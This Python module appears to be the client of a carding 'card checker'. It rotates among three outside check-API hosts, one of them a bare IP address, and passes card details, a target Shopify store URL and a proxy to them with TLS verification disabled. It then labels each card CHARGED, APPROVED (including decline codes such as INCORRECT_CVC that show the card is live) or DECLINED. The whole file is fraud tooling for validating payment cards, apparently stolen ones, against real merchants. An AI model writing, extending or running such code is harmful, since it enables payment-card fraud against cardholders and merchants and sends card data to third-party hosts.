"""HTTP client for the external Shopify check API."""

from __future__ import annotations

import itertools
import json
import threading
import time
from typing import Any
from urllib.parse import quote_plus

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SHOPIFY_APIS = [
    "https://nullapis.com/",
    "http://62.72.20.10:8081/",
    "https://valiant-renewal-production-b5f6.up.railway.app/",
]

_api_cycle = itertools.cycle(SHOPIFY_APIS)
_api_lock = threading.Lock()


def _next_api() -> str:
    with _api_lock:
        return next(_api_cycle)


LIVE_CODES = frozenset({
    "INCORRECT_CVC", "INVALID_CVC", "INSUFFICIENT_FUNDS",
    "AVS_CVC_CHECK_FAILED", "AVS_FAILED", "OTP_REQUIRED",
    "DELIVERY_INVALID_POSTAL_CODE_FOR_COUNTRY",
    "PAYMENTS_INVALID_POSTAL_CODE_FOR_COUNTRY",
})


def call_shopify_api(card: str, site_url: str, proxy_raw: str | None) -> dict[str, Any]:
    api_base = _next_api()
    t0 = time.perf_counter()
    url = f"{api_base.rstrip('/')}/?{card}&url={quote_plus(site_url)}"
    if proxy_raw:
        url += f"&proxy={quote_plus(proxy_raw)}"
    try:
        r = requests.get(url, timeout=180, verify=False)
        elapsed = f"{round((time.perf_counter() - t0) * 1000)}ms"
        text = (r.text or "").strip()
        try:
            data = r.json()
        except json.JSONDecodeError:
            return {
                "status": "ERROR",
                "response": text[:500] or f"HTTP {r.status_code}",
                "price": "N/A",
                "gate": "N/A",
                "site": site_url,
                "time": elapsed,
            }

        resp_msg = str(data.get("Response", data.get("response", "")) or "")
        price = str(data.get("Price", data.get("price", "N/A")) or "N/A")
        gate = str(data.get("Gate", data.get("gate", "Shopify Payments")) or "Shopify Payments")
        site = str(data.get("Site", data.get("site", site_url)) or site_url)
        charged = data.get("Charged") == "True"
        approved = data.get("Approved") == "True"

        if charged:
            status = "CHARGED"
            response = "Order Placed"
        elif approved or resp_msg.upper() in LIVE_CODES:
            status = "APPROVED"
            response = resp_msg
        elif resp_msg in ("PROXY DEAD", "") or "error" in resp_msg.lower():
            status = "ERROR"
            response = resp_msg or "Empty response"
        else:
            status = "DECLINED"
            response = resp_msg

        return {
            "status": status,
            "response": response,
            "price": price,
            "gate": gate,
            "site": site,
            "time": elapsed,
        }
    except requests.RequestException as e:
        elapsed = f"{round((time.perf_counter() - t0) * 1000)}ms"
        return {
            "status": "ERROR",
            "response": str(e)[:400],
            "price": "N/A",
            "gate": "N/A",
            "site": site_url,
            "time": elapsed,
        }
